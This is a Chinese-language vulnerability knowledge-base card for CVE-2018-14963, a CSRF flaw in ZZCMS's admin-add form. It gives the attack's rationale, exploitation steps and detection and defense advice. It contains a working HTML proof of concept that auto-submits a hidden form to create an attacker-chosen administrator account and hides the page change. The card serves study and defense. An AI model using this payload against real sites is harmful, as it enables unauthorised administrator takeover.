---
id: web-generic-csrf-zzcms-adminadd-add-admin-no-token
title: ZZCMS 后台 /admin/adminadd.php?action=add 添加管理员表单无 CSRF Token：跨站自动提交表单（groupid/admins/passs/passs2）借管理员会话新增管理员
type: scenario
domain: web
path: web/generic/csrf
technique: zzcms-adminadd-add-admin-csrf
tags:
- php
- cms
- zzcms
- csrf
- admin-add
- no-token
cve:
- CVE-2018-14963
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1427
  verified_at: '2026-12-20T14:37:17+08:00'
  notes: 已对照原文核对：CVE-2018-14963，后台 /admin/adminadd.php?action=add 添加管理员表单无 CSRF token，PoC 字段 groupid/admins/passs/passs2 与 POST 方法、诱导管理员访问即新增管理员，与原文一致；卡片 PoC 用占位用户名/密码并加自动 submit 属等价增强。dedup 仅命中自身；related 为其它 CMS 的同型无 token 添加管理员 CSRF 卡（jtbc/XYHCMS/BageCMS 等，按库内 per-CMS 先例判 new），非同一端点/同一链。cve=[CVE-2018-14963] 与原文一致；未设 affected_versions 合理；domain=web 与 path=web/generic/csrf 一致；非 DoS。
url: /docs/web/generic/csrf/web-generic-csrf-zzcms-adminadd-add-admin-no-token/
draft: false
kb_aliases:
- CVE-2018-14963
- zzcms CSRF 添加管理员
- adminadd.php CSRF
- 无 token 后台添加管理员
- 后台表单 CSRF 提权
---

## 一句话结论

ZZCMS 后台「添加管理员」的敏感表单 `/admin/adminadd.php?action=add` 没有设置/校验 CSRF Token（也无 Referer 等防护）：攻击者构造一个跨站自动提交的表单（字段 `groupid`、`admins`、`passs`、`passs2`），诱导已登录后台的管理员访问，浏览器自动携带管理员会话 Cookie 提交，即新增一个攻击者指定的管理员账号。

## 原理

- **CSRF 成立条件**：浏览器在跨站表单提交时会自动附带目标域 Cookie；服务端只要不校验「请求是否来自本站的预期表单」（Token、Referer/Origin、自定义头），就无法区分管理员本人操作与第三方页面伪造的请求。
- **该接口没有任何防护**：`/admin/adminadd.php` 的 `action=add` 分支只按表单字段（`groupid=1` 管理员组、`admins` 用户名、`passs`/`passs2` 密码）创建管理员，不校验 CSRF Token，也没有 Referer 校验（原文：「敏感操作的表单没有设置 token」）。
- **锁定管理员会话即可**：受害者是已登录后台的管理员本人，Cookie 随表单提交；表单可自动 `submit`（配合 `history.pushState` 隐藏跳转痕迹），无需 JS 读响应即可完成写入。
- **提权效果**：新增的管理员账号立即生效，攻击者用自己的用户名/密码登录后台，获得完整后台权限。

## 触发条件

- 目标为含该问题的 ZZCMS 版本（原文 8.3；CVE-2018-14963）。
- 存在已登录后台的管理员会访问攻击者可控页面（典型：钓鱼链接/水坑）。
- 后台管理员表单无 CSRF Token/Referer 校验；管理员浏览器 Cookie 的 SameSite 未阻断跨站 POST（默认 Lax 下 POST 不携带，但旧版本/同站子域等仍可利用；原文直接按无防护处理）。

## 利用步骤

1. 确认后台 `adminadd.php?action=add` 表单无 token 字段、响应里也无 CSRF 校验。
2. 搭建攻击页面，放自动提交到 `http://<target>/admin/adminadd.php?action=add` 的隐藏表单（见 PoC）。
3. 诱导已登录的管理员访问该页面；表单以管理员 Cookie 自动提交。
4. 攻击者用自己在表单里设定的用户名/密码登录后台，确认已获得管理员权限。

## PoC

```html
<html>
  <body>
  <script>history.pushState('', '', '/')</script>
    <form action="http://TARGET/admin/adminadd.php?action=add" method="POST">
      <input type="hidden" name="groupid" value="1" />
      <input type="hidden" name="admins" value="attacker" />
      <input type="hidden" name="passs" value="Passw0rd!" />
      <input type="hidden" name="passs2" value="Passw0rd!" />
      <input type="submit" value="Submit request" />
    </form>
    <script>document.forms[0].submit();</script>
  </body>
</html>
```

## 变体与关联

- 关联（同型「无 token 添加管理员 CSRF」各 CMS 卡）：[[web-generic-csrf-xyhcms-auth-adduser-no-token-admin-create]]、[[web-generic-csrf-bagecms-admin-create-no-token-add-super-admin]]、[[web-generic-csrf-jtbc-admin-manage-add-without-token]]、[[web-generic-csrf-wuzhicms-admin-power-add-frontend-account]]。
- 变体：同类无 token 后台敏感动作还有改管理员密码、写模板等；GET 型操作更易利用（img/自动跳转即可）。
- 边界：Cookie 生效依赖管理员处于登录态；SameSite=Strict/Lax 下跨站 POST 不携带会话 Cookie；若后台另有 Referer 白名单则需绕过。

## 检测与防御

- 检测：后台添加管理员请求缺少 CSRF Token；来源 Referer 为外域；短时间内出现新建管理员 + 管理员访问过可疑页面。
- 防御：所有后台状态变更表单加 CSRF Token 并校验，或校验 Origin/Referer；Cookie 设 SameSite=Lax/Strict；敏感操作二次确认/验证码；审计新增管理员日志。
